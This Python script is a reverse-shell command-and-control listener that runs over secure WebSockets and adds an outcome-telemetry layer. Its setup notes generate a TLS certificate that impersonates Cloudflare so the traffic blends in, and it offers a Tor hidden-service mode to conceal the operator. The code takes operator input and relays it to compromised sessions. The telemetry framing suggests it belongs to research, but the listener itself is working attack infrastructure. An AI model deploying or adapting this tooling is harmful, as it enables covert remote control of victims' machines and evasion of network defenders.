#!/usr/bin/env python3
"""WSS reverse-shell listener (Linux ERS) with sanitized outcome telemetry.

The listener is an *observer*: it forwards operator input and records
coarse events (session/task windows, output size buckets, prompt/close
flags) to ``telemetry/<run-id>/events.jsonl``.  It never records command
text or raw output, and it never lets the analysis layer control a
session.

Setup (direct mode)::

    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:prime256v1 \\
      -keyout key.pem -out cert.pem -days 730 -nodes \\
      -subj '/C=US/ST=California/O=Cloudflare Inc/CN=cdn-wss.cloudflare.com'
    pip install websockets
    python3 listener.py [port]

Setup (Tor hidden service mode): configure the hidden service to forward
to ``127.0.0.1:443``; when ``/var/lib/tor/c2_hidden/hostname`` exists the
listener binds loopback automatically.

Telemetry is on by default.  Disable it with ``--no-telemetry``.
"""

from __future__ import annotations

import argparse
import asyncio
import os
import sys
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

try:
    from analysis.bridge import ListenerConfig, run_listener
except ImportError as exc:  # pragma: no cover - dependency hint
    print(f"[!] cannot import analysis package: {exc}")
    print("    Run from the repository root or keep the analysis/ directory beside ERS/.")
    sys.exit(1)

ONION_HOSTNAME = Path("/var/lib/tor/c2_hidden/hostname")


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="ERS WSS listener with outcome telemetry")
    parser.add_argument("port", nargs="?", type=int, default=443, help="listen port (default 443)")
    parser.add_argument("--host", default=None,
                        help="bind address (default: 127.0.0.1 behind Tor, else 0.0.0.0)")
    parser.add_argument("--cert", default="cert.pem", help="TLS certificate path")
    parser.add_argument("--key", default="key.pem", help="TLS private key path")
    parser.add_argument("--token", default=os.environ.get("ERS_LISTENER_TOKEN"),
                        help="require 'Authorization: Bearer <token>' (or set ERS_LISTENER_TOKEN)")
    parser.add_argument("--run-id", default=None, help="opaque run identifier for telemetry")
    parser.add_argument("--telemetry-dir", default=None, help="telemetry root directory")
    parser.add_argument("--no-telemetry", action="store_true", help="disable JSONL recording")
    return parser.parse_args(argv)


def resolve_host(explicit: str | None) -> str:
    if explicit:
        return explicit
    return "127.0.0.1" if ONION_HOSTNAME.exists() else "0.0.0.0"


def main(argv: list[str] | None = None) -> None:
    args = parse_args(argv)
    host = resolve_host(args.host)
    if args.host is None:
        if host == "127.0.0.1":
            print("[*] Tor hidden-service marker found; binding loopback only.")
        else:
            print("[*] No Tor marker; binding all interfaces for lab/direct mode.")

    config = ListenerConfig(
        host=host,
        port=args.port,
        cert=args.cert,
        key=args.key,
        token=args.token,
        telemetry=not args.no_telemetry,
        run_id=args.run_id,
        telemetry_dir=args.telemetry_dir,
    )
    try:
        asyncio.run(run_listener(config))
    except KeyboardInterrupt:
        print("\n[*] Listener stopped.")


if __name__ == "__main__":
    main()
